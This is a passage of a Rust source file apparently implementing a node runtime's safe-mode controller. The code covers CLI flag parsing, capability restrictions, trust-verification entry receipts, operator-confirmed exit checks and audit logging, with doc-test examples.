                crash_count,
                window_secs,
            } => {
                write!(f, "crash_loop({crash_count} in {window_secs}s)")
            }
            Self::CrashTrackingFailure { detail } => {
                write!(f, "crash_tracking_failure({detail})")
            }
            Self::EpochMismatch {
                local_epoch,
                peer_epoch,
            } => {
                write!(f, "epoch_mismatch(local={local_epoch}, peer={peer_epoch})")
            }
        }
    }
}

/// Operation flags parsed from CLI arguments.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct OperationFlags {
    /// Whether `--safe-mode` was passed.
    pub safe_mode: bool,
    /// Whether `--degraded` was passed.
    pub degraded: bool,
    /// Whether `--read-only` was passed.
    pub read_only: bool,
    /// Whether `--no-network` was passed.
    pub no_network: bool,
}

impl OperationFlags {
    /// Create flags with all options disabled.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::OperationFlags;
    ///
    /// let flags = OperationFlags::none();
    /// assert!(!flags.any_active());
    /// assert!(flags.active_flag_names().is_empty());
    /// ```
    pub fn none() -> Self {
        Self {
            safe_mode: false,
            degraded: false,
            read_only: false,
            no_network: false,
        }
    }

    /// Create flags with only safe-mode enabled.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::OperationFlags;
    ///
    /// let flags = OperationFlags::safe_mode_only();
    /// assert!(flags.safe_mode);
    /// assert_eq!(flags.active_flag_names(), vec!["--safe-mode"]);
    /// ```
    pub fn safe_mode_only() -> Self {
        Self {
            safe_mode: true,
            degraded: false,
            read_only: false,
            no_network: false,
        }
    }

    /// Parse flags from a list of CLI arguments.
    ///
    /// Returns `Err` if an unknown flag is encountered.
    /// INV-SMO-FLAGPARSE: Deterministic parsing, unknown flags produce structured error.
    ///
    /// # Examples
    ///
    /// ```
    /// # fn main() -> Result<(), Box<dyn std::error::Error>> {
    /// use frankenengine_node::runtime::safe_mode::OperationFlags;
    ///
    /// let flags = OperationFlags::parse_args(&["--safe-mode", "--no-network"])?;
    /// assert!(flags.safe_mode);
    /// assert!(flags.no_network);
    /// # Ok(())
    /// # }
    /// ```
    pub fn parse_args(args: &[&str]) -> Result<Self, SafeModeError> {
        let mut flags = Self::none();
        for &arg in args {
            match arg {
                "--safe-mode" => flags.safe_mode = true,
                "--degraded" => flags.degraded = true,
                "--read-only" => flags.read_only = true,
                "--no-network" => flags.no_network = true,
                other => {
                    return Err(SafeModeError::UnknownFlag {
                        flag: other.to_string(),
                        recovery_hint: format!(
                            "Valid flags: --safe-mode, --degraded, --read-only, --no-network. Got: {other}"
                        ),
                    });
                }
            }
        }
        Ok(flags)
    }

    /// Detect flag conflicts and return advisory event codes.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{OperationFlags, SMO_003_FLAG_CONFLICT};
    ///
    /// let flags = OperationFlags { safe_mode: true, degraded: true, read_only: false, no_network: false };
    /// let conflicts = flags.detect_conflicts();
    /// assert_eq!(conflicts[0].code, SMO_003_FLAG_CONFLICT);
    /// ```
    pub fn detect_conflicts(&self) -> Vec<SafeModeEvent> {
        let mut events = Vec::new();
        // SMO-003: safe-mode + degraded is redundant.
        if self.safe_mode && self.degraded {
            events.push(SafeModeEvent {
                code: SMO_003_FLAG_CONFLICT.to_string(),
                message:
                    "safe-mode already restricts more than degraded mode; --degraded is redundant"
                        .to_string(),
                severity: EventSeverity::Warn,
            });
        }
        events
    }

    /// Check whether any restrictive flag is active.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::OperationFlags;
    ///
    /// assert!(!OperationFlags::none().any_active());
    /// assert!(OperationFlags::safe_mode_only().any_active());
    /// ```
    pub fn any_active(&self) -> bool {
        self.safe_mode || self.degraded || self.read_only || self.no_network
    }

    /// Return the set of active flag names (sorted for determinism).
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::OperationFlags;
    ///
    /// let flags = OperationFlags { safe_mode: true, degraded: false, read_only: true, no_network: false };
    /// assert_eq!(flags.active_flag_names(), vec!["--safe-mode", "--read-only"]);
    /// ```
    pub fn active_flag_names(&self) -> Vec<String> {
        let mut names = Vec::new();
        if self.safe_mode {
            names.push("--safe-mode".to_string());
        }
        if self.degraded {
            names.push("--degraded".to_string());
        }
        if self.read_only {
            names.push("--read-only".to_string());
        }
        if self.no_network {
            names.push("--no-network".to_string());
        }
        names
    }
}

impl Default for OperationFlags {
    fn default() -> Self {
        Self::none()
    }
}

/// Capability that can be restricted in safe mode.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
pub enum Capability {
    ExtensionLoading,
    TrustDelegations,
    TrustLedgerWrites,
    OutboundNetwork,
    ScheduledTasks,
    NonEssentialListeners,
}

impl Capability {
    /// Return all defined capabilities.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::Capability;
    ///
    /// let capabilities = Capability::all();
    /// assert!(capabilities.contains(&Capability::OutboundNetwork));
    /// ```
    pub fn all() -> Vec<Self> {
        vec![
            Self::ExtensionLoading,
            Self::TrustDelegations,
            Self::TrustLedgerWrites,
            Self::OutboundNetwork,
            Self::ScheduledTasks,
            Self::NonEssentialListeners,
        ]
    }

    /// Return the human-readable label for this capability.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::Capability;
    ///
    /// assert_eq!(Capability::TrustLedgerWrites.label(), "trust_ledger_writes");
    /// ```
    pub fn label(&self) -> &'static str {
        match self {
            Self::ExtensionLoading => "extension_loading",
            Self::TrustDelegations => "trust_delegations",
            Self::TrustLedgerWrites => "trust_ledger_writes",
            Self::OutboundNetwork => "outbound_network",
            Self::ScheduledTasks => "scheduled_tasks",
            Self::NonEssentialListeners => "non_essential_listeners",
        }
    }
}

impl fmt::Display for Capability {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{}", self.label())
    }
}

/// Event severity level.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub enum EventSeverity {
    Info,
    Warn,
    Error,
}

impl fmt::Display for EventSeverity {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Info => write!(f, "INFO"),
            Self::Warn => write!(f, "WARN"),
            Self::Error => write!(f, "ERROR"),
        }
    }
}

/// A safe-mode event emitted during operation.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SafeModeEvent {
    pub code: String,
    pub message: String,
    pub severity: EventSeverity,
}

/// Error types for safe-mode operations.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub enum SafeModeError {
    /// Unknown CLI flag encountered.
    UnknownFlag { flag: String, recovery_hint: String },
    /// Attempted restricted operation in safe mode.
    CapabilityRestricted {
        capability: Capability,
        recovery_hint: String,
    },
    /// Exit precondition not met.
    ExitPreconditionFailed {
        reason: String,
        recovery_hint: String,
    },
    /// Trust re-verification failed.
    TrustVerificationFailed {
        inconsistencies: Vec<String>,
        recovery_hint: String,
    },
}

impl fmt::Display for SafeModeError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::UnknownFlag {
                flag,
                recovery_hint,
            } => {
                write!(f, "unknown flag: {flag} (hint: {recovery_hint})")
            }
            Self::CapabilityRestricted {
                capability,
                recovery_hint,
            } => {
                write!(
                    f,
                    "capability restricted: {capability} (hint: {recovery_hint})"
                )
            }
            Self::ExitPreconditionFailed {
                reason,
                recovery_hint,
            } => {
                write!(
                    f,
                    "exit precondition failed: {reason} (hint: {recovery_hint})"
                )
            }
            Self::TrustVerificationFailed {
                inconsistencies,
                recovery_hint,
            } => {
                write!(
                    f,
                    "trust verification failed: {} inconsistencies (hint: {recovery_hint})",
                    inconsistencies.len()
                )
            }
        }
    }
}

impl std::error::Error for SafeModeError {}

/// Configuration for safe-mode behavior.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SafeModeConfig {
    /// Whether safe mode is activated by config.
    pub safe_mode: bool,
    /// Crash loop threshold: max crashes before auto-entry.
    pub crash_loop_threshold: u32,
    /// Crash loop window duration in seconds.
    pub crash_loop_window_secs: u64,
    /// Whether to check environment variable for safe mode.
    pub check_env_var: bool,
    /// Name of the environment variable.
    pub env_var_name: String,
}

impl Default for SafeModeConfig {
    fn default() -> Self {
        Self {
            safe_mode: false,
            crash_loop_threshold: 3,
            crash_loop_window_secs: 60,
            check_env_var: true,
            env_var_name: "FRANKEN_SAFE_MODE".to_string(),
        }
    }
}

/// Anomaly classification for trust verification findings.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AnomalyClassification {
    /// Evidence ledger is empty — no trust state to verify.
    EmptyEvidenceLedger,
    /// Trust state hash is missing or empty.
    MissingTrustHash,
    /// Evidence entry failed integrity check (hash mismatch).
    EvidenceIntegrityFailure { entry_index: usize, detail: String },
    /// Trust state hash does not match computed digest.
    TrustHashMismatch { expected: String, actual: String },
    /// Evidence frontier is stale (last entry too old).
    StaleFrontier { last_epoch: u64, current_epoch: u64 },
    /// Crash loop pattern detected.
    CrashLoopDetected { crash_count: u32, window_secs: u64 },
    /// Crash accounting is ambiguous or has exhausted its bounded storage.
    CrashTrackingFailure { detail: String },
    /// Control epoch mismatch with federation peers.
    EpochMismatch { local_epoch: u64, peer_epoch: u64 },
}

/// Degraded-mode disposition: what the system should do about high-risk operations.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DegradedDisposition {
    /// All checks passed; normal operation allowed.
    Normal,
    /// Uncertainty widened; non-essential operations blocked.
    WidenUncertainty,
    /// Fail-closed: all privileged operations blocked.
    FailClosed,
}

/// Input to trust re-verification: the evidence state to walk.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct TrustVerificationInput {
    /// The claimed trust state hash.
    pub trust_state_hash: String,
    /// Evidence entries to verify (each entry is a hash string).
    pub evidence_entries: Vec<String>,
    /// Current epoch for freshness checks.
    pub current_epoch: u64,
    /// Epoch of the last evidence entry (0 if unknown).
    pub last_evidence_epoch: u64,
    /// Staleness threshold in epoch units.
    pub staleness_threshold: u64,
    /// Entry reason triggering this verification.
    pub entry_reason: SafeModeEntryReason,
    /// Timestamp for the receipt (RFC-3339).
    pub timestamp: String,
}

/// Receipt produced by trust re-verification on safe-mode entry.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SafeModeEntryReceipt {
    pub timestamp: String,
    pub entry_reason: SafeModeEntryReason,
    pub trust_state_hash: String,
    pub inconsistencies: Vec<String>,
    pub anomalies: Vec<AnomalyClassification>,
    pub disposition: DegradedDisposition,
    pub trust_proof_digest: String,
    pub pass: bool,
}

fn entry_reason_anomalies(reason: &SafeModeEntryReason) -> Vec<AnomalyClassification> {
    match reason {
        SafeModeEntryReason::CrashLoop {
            crash_count,
            window_secs,
        } => {
            vec![AnomalyClassification::CrashLoopDetected {
                crash_count: *crash_count,
                window_secs: *window_secs,
            }]
        }
        SafeModeEntryReason::CrashTrackingFailure { detail } => {
            vec![AnomalyClassification::CrashTrackingFailure {
                detail: detail.clone(),
            }]
        }
        SafeModeEntryReason::EpochMismatch {
            local_epoch,
            peer_epoch,
        } => {
            vec![AnomalyClassification::EpochMismatch {
                local_epoch: *local_epoch,
                peer_epoch: *peer_epoch,
            }]
        }
        _ => Vec::new(),
    }
}

fn entry_reason_fallback_disposition(reason: &SafeModeEntryReason) -> Option<DegradedDisposition> {
    match reason {
        SafeModeEntryReason::TrustCorruption | SafeModeEntryReason::CrashTrackingFailure { .. } => {
            Some(DegradedDisposition::FailClosed)
        }
        SafeModeEntryReason::CrashLoop { .. } | SafeModeEntryReason::EpochMismatch { .. } => {
            Some(DegradedDisposition::WidenUncertainty)
        }
        SafeModeEntryReason::ExplicitFlag
        | SafeModeEntryReason::EnvironmentVariable
        | SafeModeEntryReason::ConfigField => None,
    }
}

fn derive_receipt_disposition(
    entry_reason: &SafeModeEntryReason,
    inconsistencies: &[String],
    anomalies: &[AnomalyClassification],
) -> DegradedDisposition {
    if anomalies.iter().any(|a| {
        matches!(
            a,
            AnomalyClassification::TrustHashMismatch { .. }
                | AnomalyClassification::EvidenceIntegrityFailure { .. }
                | AnomalyClassification::CrashTrackingFailure { .. }
        )
    }) {
        DegradedDisposition::FailClosed
    } else if !anomalies.is_empty() || !inconsistencies.is_empty() {
        DegradedDisposition::WidenUncertainty
    } else {
        entry_reason_fallback_disposition(entry_reason).unwrap_or(DegradedDisposition::Normal)
    }
}

impl SafeModeEntryReceipt {
    /// Create a new entry receipt with anomaly classifications and disposition.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{
    ///     DegradedDisposition, SafeModeEntryReason, SafeModeEntryReceipt,
    /// };
    ///
    /// let receipt = SafeModeEntryReceipt::new(
    ///     "2026-04-25T00:00:00Z",
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "sha256:trusted",
    ///     Vec::new(),
    ///     Vec::new(),
    /// );
    /// assert_eq!(receipt.disposition, DegradedDisposition::Normal);
    /// assert!(receipt.pass);
    /// ```
    pub fn new(
        timestamp: &str,
        entry_reason: SafeModeEntryReason,
        trust_state_hash: &str,
        inconsistencies: Vec<String>,
        anomalies: Vec<AnomalyClassification>,
    ) -> Self {
        let disposition = derive_receipt_disposition(&entry_reason, &inconsistencies, &anomalies);
        let pass = disposition == DegradedDisposition::Normal;

        // Compute trust proof digest over state + anomalies.
        let trust_proof_digest =
            compute_trust_proof_digest(trust_state_hash, &inconsistencies, &anomalies, timestamp);

        Self {
            timestamp: timestamp.to_string(),
            entry_reason,
            trust_state_hash: trust_state_hash.to_string(),
            inconsistencies,
            anomalies,
            disposition,
            trust_proof_digest,
            pass,
        }
    }

    /// Serialize to canonical JSON.
    ///
    /// # Examples
    ///
    /// ```
    /// # fn main() -> Result<(), Box<dyn std::error::Error>> {
    /// use frankenengine_node::runtime::safe_mode::{SafeModeEntryReason, SafeModeEntryReceipt};
    ///
    /// let receipt = SafeModeEntryReceipt::new(
    ///     "2026-04-25T00:00:00Z",
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "sha256:trusted",
    ///     Vec::new(),
    ///     Vec::new(),
    /// );
    /// let json = receipt.to_json()?;
    /// assert!(json.contains("trust_proof_digest"));
    /// # Ok(())
    /// # }
    /// ```
    pub fn to_json(&self) -> Result<String, serde_json::Error> {
        serde_json::to_string_pretty(self)
    }
}

/// Result of pre-exit verification.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ExitVerification {
    pub trust_state_consistent: bool,
    pub no_unresolved_incidents: bool,
    pub evidence_ledger_intact: bool,
    pub operator_confirmed: bool,
}

impl ExitVerification {
    /// Check whether all pre-exit conditions are met.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::ExitVerification;
    ///
    /// let verification = ExitVerification {
    ///     trust_state_consistent: true,
    ///     no_unresolved_incidents: true,
    ///     evidence_ledger_intact: true,
    ///     operator_confirmed: true,
    /// };
    /// assert!(verification.all_passed());
    /// ```
    pub fn all_passed(&self) -> bool {
        self.trust_state_consistent
            && self.no_unresolved_incidents
            && self.evidence_ledger_intact
            && self.operator_confirmed
    }

    /// Return the list of failed checks.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::ExitVerification;
    ///
    /// let verification = ExitVerification {
    ///     trust_state_consistent: false,
    ///     no_unresolved_incidents: true,
    ///     evidence_ledger_intact: true,
    ///     operator_confirmed: false,
    /// };
    /// assert_eq!(verification.failed_checks(), vec!["trust_state_consistent", "operator_confirmed"]);
    /// ```
    pub fn failed_checks(&self) -> Vec<String> {
        let mut failed = Vec::new();
        if !self.trust_state_consistent {
            failed.push("trust_state_consistent".to_string());
        }
        if !self.no_unresolved_incidents {
            failed.push("no_unresolved_incidents".to_string());
        }
        if !self.evidence_ledger_intact {
            failed.push("evidence_ledger_intact".to_string());
        }
        if !self.operator_confirmed {
            failed.push("operator_confirmed".to_string());
        }
        failed
    }
}

/// Status report for safe-mode state.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SafeModeStatus {
    pub safe_mode_active: bool,
    pub entry_reason: Option<SafeModeEntryReason>,
    pub entry_timestamp: Option<String>,
    pub duration_seconds: u64,
    pub suspended_capabilities: Vec<String>,
    pub trust_state_hash: Option<String>,
    pub unresolved_incidents: u32,
    pub active_flags: Vec<String>,
}

impl SafeModeStatus {
    /// Create an inactive status report.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::SafeModeStatus;
    ///
    /// let status = SafeModeStatus::inactive();
    /// assert!(!status.safe_mode_active);
    /// assert!(status.suspended_capabilities.is_empty());
    /// ```
    pub fn inactive() -> Self {
        Self {
            safe_mode_active: false,
            entry_reason: None,
            entry_timestamp: None,
            duration_seconds: 0,
            suspended_capabilities: Vec::new(),
            trust_state_hash: None,
            unresolved_incidents: 0,
            active_flags: Vec::new(),
        }
    }

    /// Serialize to canonical JSON.
    ///
    /// # Examples
    ///
    /// ```
    /// # fn main() -> Result<(), Box<dyn std::error::Error>> {
    /// use frankenengine_node::runtime::safe_mode::SafeModeStatus;
    ///
    /// let json = SafeModeStatus::inactive().to_json()?;
    /// assert!(json.contains("safe_mode_active"));
    /// # Ok(())
    /// # }
    /// ```
    pub fn to_json(&self) -> Result<String, serde_json::Error> {
        serde_json::to_string_pretty(self)
    }
}

/// Audit entry for safe-mode transitions.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SafeModeAuditEntry {
    pub timestamp: String,
    pub action: SafeModeAction,
    pub reason: Option<SafeModeEntryReason>,
    pub operator_id: Option<String>,
    pub details: String,
}

/// Safe-mode transition action.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub enum SafeModeAction {
    Enter,
    Exit,
    CapabilityRestricted,
    ExitDenied,
}

impl fmt::Display for SafeModeAction {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Enter => write!(f, "enter"),
            Self::Exit => write!(f, "exit"),
            Self::CapabilityRestricted => write!(f, "capability_restricted"),
            Self::ExitDenied => write!(f, "exit_denied"),
        }
    }
}

// ---------------------------------------------------------------------------
// Controller
// ---------------------------------------------------------------------------

/// The safe-mode controller manages the lifecycle of safe-mode operation.
///
/// INV-SMO-DETERMINISTIC: The controller produces identical output for identical input.
/// INV-SMO-RESTRICTED: Capability checks enforce safe-mode restrictions.
/// INV-SMO-RECOVERY: Exit requires explicit operator action and verification.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SafeModeController {
    active: bool,
    entry_reason: Option<SafeModeEntryReason>,
    entry_timestamp: Option<String>,
    flags: OperationFlags,
    config: SafeModeConfig,
    restricted_capabilities: BTreeSet<Capability>,
    events: Vec<SafeModeEvent>,
    audit_log: Vec<SafeModeAuditEntry>,
    entry_receipt: Option<SafeModeEntryReceipt>,
    unresolved_incidents: u32,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    native_crashes: Vec<NativeCrashRecord>,
    #[serde(default)]
    last_native_crash_update_epoch_secs: u64,
}

impl SafeModeController {
    /// Create a new controller with default configuration.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeConfig, SafeModeController};
    ///
    /// let controller = SafeModeController::new(SafeModeConfig::default());
    /// assert!(!controller.is_active());
    /// ```
    pub fn new(config: SafeModeConfig) -> Self {
        Self {
            active: false,
            entry_reason: None,
            entry_timestamp: None,
            flags: OperationFlags::none(),
            config,
            restricted_capabilities: BTreeSet::new(),
            events: Vec::new(),
            audit_log: Vec::new(),
            entry_receipt: None,
            unresolved_incidents: 0,
            native_crashes: Vec::new(),
            last_native_crash_update_epoch_secs: 0,
        }
    }

    /// Create a controller with default config.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::SafeModeController;
    ///
    /// let controller = SafeModeController::with_default_config();
    /// assert_eq!(controller.config().env_var_name, "FRANKEN_SAFE_MODE");
    /// ```
    pub fn with_default_config() -> Self {
        Self::new(SafeModeConfig::default())
    }

    fn emit_event(&mut self, event: SafeModeEvent) {
        push_bounded(&mut self.events, event, MAX_EVENTS);
    }

    fn emit_audit(&mut self, entry: SafeModeAuditEntry) {
        push_bounded(&mut self.audit_log, entry, MAX_AUDIT_LOG_ENTRIES);
    }

    /// Enter safe mode with the given reason and timestamp.
    ///
    /// INV-SMO-DETERMINISTIC: The resulting state is a pure function of the inputs.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeController, SafeModeEntryReason};
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.enter_safe_mode(
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "2026-04-25T00:00:00Z",
    ///     "sha256:trusted",
    ///     Vec::new(),
    /// );
    /// assert!(controller.is_active());
    /// assert!(controller.entry_receipt().is_some());
    /// ```
    pub fn enter_safe_mode(
        &mut self,
        reason: SafeModeEntryReason,
        timestamp: &str,
        trust_state_hash: &str,
        inconsistencies: Vec<String>,
    ) {
        self.active = true;
        self.entry_reason = Some(reason.clone());
        self.entry_timestamp = Some(timestamp.to_string());

        // INV-SMO-RESTRICTED: Apply capability restrictions.
        self.restricted_capabilities.clear();
        self.restricted_capabilities
            .insert(Capability::ExtensionLoading);
        self.restricted_capabilities
            .insert(Capability::TrustDelegations);
        self.restricted_capabilities
            .insert(Capability::TrustLedgerWrites);
        self.restricted_capabilities
            .insert(Capability::OutboundNetwork);
        self.restricted_capabilities
            .insert(Capability::ScheduledTasks);
        self.restricted_capabilities
            .insert(Capability::NonEssentialListeners);

        // Create entry receipt with anomaly classifications.
        let mut anomalies = Vec::new();
        if !inconsistencies.is_empty() {
            // Classify caller-supplied inconsistencies as evidence integrity failures.
            for (i, inc) in inconsistencies.iter().enumerate() {
                anomalies.push(AnomalyClassification::EvidenceIntegrityFailure {
                    entry_index: i,
                    detail: inc.clone(),
                });
            }
        }
        anomalies.extend(entry_reason_anomalies(&reason));
        let receipt = SafeModeEntryReceipt::new(
            timestamp,
            reason.clone(),
            trust_state_hash,
            inconsistencies,
            anomalies,
        );
        self.entry_receipt = Some(receipt);

        // Emit SMO-001 activation event.
        self.emit_event(SafeModeEvent {
            code: SMO_001_SAFE_MODE_ACTIVATED.to_string(),
            message: format!("Safe mode activated: {reason}"),
            severity: EventSeverity::Info,
        });

        // Emit SMO-002 for each restricted capability.
        let caps: Vec<Capability> = self.restricted_capabilities.iter().cloned().collect();
        for cap in &caps {
            self.emit_event(SafeModeEvent {
                code: SMO_002_CAPABILITY_RESTRICTED.to_string(),
                message: format!("Capability restricted: {cap}"),
                severity: EventSeverity::Warn,
            });
        }

        // Log audit entry.
        self.emit_audit(SafeModeAuditEntry {
            timestamp: timestamp.to_string(),
            action: SafeModeAction::Enter,
            reason: Some(reason),
            operator_id: None,
            details: "Safe mode entered".to_string(),
        });
    }

    /// Enter degraded state (automatic trigger).
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeController, SafeModeEntryReason};
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.enter_degraded_state(
    ///     SafeModeEntryReason::CrashLoop { crash_count: 4, window_secs: 60 },
    ///     "2026-04-25T00:00:00Z",
    /// );
    /// assert!(controller.is_active());
    /// assert!(!controller.events().is_empty());
    /// ```
    pub fn enter_degraded_state(&mut self, reason: SafeModeEntryReason, timestamp: &str) {
        // Emit SMO-004 for degraded state.
        self.emit_event(SafeModeEvent {
            code: SMO_004_DEGRADED_STATE_ENTERED.to_string(),
            message: format!("Degraded state entered: {reason}"),
            severity: EventSeverity::Warn,
        });

        // Then activate full safe mode.
        self.enter_safe_mode(reason, timestamp, "degraded-no-hash", Vec::new());
    }

    /// Attempt to exit safe mode.
    ///
    /// INV-SMO-RECOVERY: Exit requires explicit operator action and verification.
    ///
    /// # Examples
    ///
    /// ```
    /// # fn main() -> Result<(), Box<dyn std::error::Error>> {
    /// use frankenengine_node::runtime::safe_mode::{
    ///     ExitVerification, SafeModeController, SafeModeEntryReason,
    /// };
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.enter_safe_mode(
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "2026-04-25T00:00:00Z",
    ///     "sha256:trusted",
    ///     Vec::new(),
    /// );
    /// let verification = ExitVerification {
    ///     trust_state_consistent: true,
    ///     no_unresolved_incidents: true,
    ///     evidence_ledger_intact: true,
    ///     operator_confirmed: true,
    /// };
    /// controller.exit_safe_mode(&verification, "operator-a", "2026-04-25T00:01:00Z")?;
    /// assert!(!controller.is_active());
    /// # Ok(())
    /// # }
    /// ```
    pub fn exit_safe_mode(
        &mut self,
        verification: &ExitVerification,
        operator_id: &str,
        timestamp: &str,
    ) -> Result<(), SafeModeError> {
        // INV-SMO-RECOVERY: exit requires safe mode to actually be active.
        if !self.active {
            return Err(SafeModeError::ExitPreconditionFailed {
                reason: "safe mode is not active".to_string(),
                recovery_hint: "Enter safe mode before attempting to exit".to_string(),
            });
        }

        if !verification.all_passed() {
            let failed = verification.failed_checks();
            self.emit_audit(SafeModeAuditEntry {
                timestamp: timestamp.to_string(),
                action: SafeModeAction::ExitDenied,
                reason: self.entry_reason.clone(),
                operator_id: Some(operator_id.to_string()),
                details: format!("Exit denied: failed checks: {}", failed.join(", ")),
            });
            return Err(SafeModeError::ExitPreconditionFailed {
                reason: format!("Failed checks: {}", failed.join(", ")),
                recovery_hint: "Resolve all failing preconditions before exiting safe mode"
                    .to_string(),
            });
        }

        self.active = false;
        self.restricted_capabilities.clear();
        // Recovery starts a fresh crash window without forgetting recent
        // attempt identities. A retry of an old panic cannot undo recovery.
        for crash in &mut self.native_crashes {
            crash.retired = true;
        }
        let exit_reason = self.entry_reason.take();

        self.emit_audit(SafeModeAuditEntry {
            timestamp: timestamp.to_string(),
            action: SafeModeAction::Exit,
            reason: exit_reason,
            operator_id: Some(operator_id.to_string()),
            details: "Safe mode exited".to_string(),
        });

        // Emit a distinct deactivation event so automation can separate entry and exit.
        self.emit_event(SafeModeEvent {
            code: SMO_005_SAFE_MODE_DEACTIVATED.to_string(),
            message: "Safe mode deactivated".to_string(),
            severity: EventSeverity::Info,
        });

        // Emit exit clearance receipt event.
        self.emit_event(SafeModeEvent {
            code: SMO_007_EXIT_CLEARANCE.to_string(),
            message: format!("Exit clearance granted by operator {operator_id}"),
            severity: EventSeverity::Info,
        });

        self.entry_timestamp = None;
        self.entry_receipt = None;

        Ok(())
    }

    /// Check whether a capability is restricted.
    ///
    /// INV-SMO-RESTRICTED: Returns structured error if restricted.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{
    ///     Capability, SafeModeController, SafeModeEntryReason,
    /// };
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.enter_safe_mode(
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "2026-04-25T00:00:00Z",
    ///     "sha256:trusted",
    ///     Vec::new(),
    /// );
    /// assert!(controller.check_capability(&Capability::OutboundNetwork).is_err());
    /// ```
    pub fn check_capability(&self, capability: &Capability) -> Result<(), SafeModeError> {
        if self.restricted_capabilities.contains(capability) {
            Err(SafeModeError::CapabilityRestricted {
                capability: capability.clone(),
                recovery_hint: format!(
                    "Exit safe mode to restore {} capability",
                    capability.label()
                ),
            })
        } else {
            Ok(())
        }
    }

    /// Whether safe mode is currently active.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::SafeModeController;
    ///
    /// let controller = SafeModeController::with_default_config();
    /// assert!(!controller.is_active());
    /// ```
    pub fn is_active(&self) -> bool {
        self.active
    }

    /// The entry reason, if safe mode is active.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeController, SafeModeEntryReason};
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.enter_safe_mode(
    ///     SafeModeEntryReason::ExplicitFlag,
    ///     "2026-04-25T00:00:00Z",
    ///     "sha256:trusted",
    ///     Vec::new(),
    /// );
    /// assert_eq!(controller.entry_reason(), Some(&SafeModeEntryReason::ExplicitFlag));
    /// ```
    pub fn entry_reason(&self) -> Option<&SafeModeEntryReason> {
        self.entry_reason.as_ref()
    }

    /// Set operation flags and detect conflicts.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{OperationFlags, SafeModeController};
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.set_flags(OperationFlags {
    ///     safe_mode: true,
    ///     degraded: true,
    ///     read_only: false,
    ///     no_network: false,
    /// });
    /// assert_eq!(controller.events().len(), 1);
    /// ```
    pub fn set_flags(&mut self, flags: OperationFlags) {
        let conflicts = flags.detect_conflicts();
        for conflict in conflicts {
            self.emit_event(conflict);
        }
        self.flags = flags;
    }

    /// Get current operation flags.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{OperationFlags, SafeModeController};
    ///
    /// let mut controller = SafeModeController::with_default_config();
    /// controller.set_flags(OperationFlags::safe_mode_only());
    /// assert!(controller.flags().safe_mode);
    /// ```
    pub fn flags(&self) -> &OperationFlags {
        &self.flags
    }

    /// Get the entry receipt.
    ///
    /// # Examples
    ///
    /// ```
    /// use frankenengine_node::runtime::safe_mode::{SafeModeController, SafeModeEntryReason};
    ///
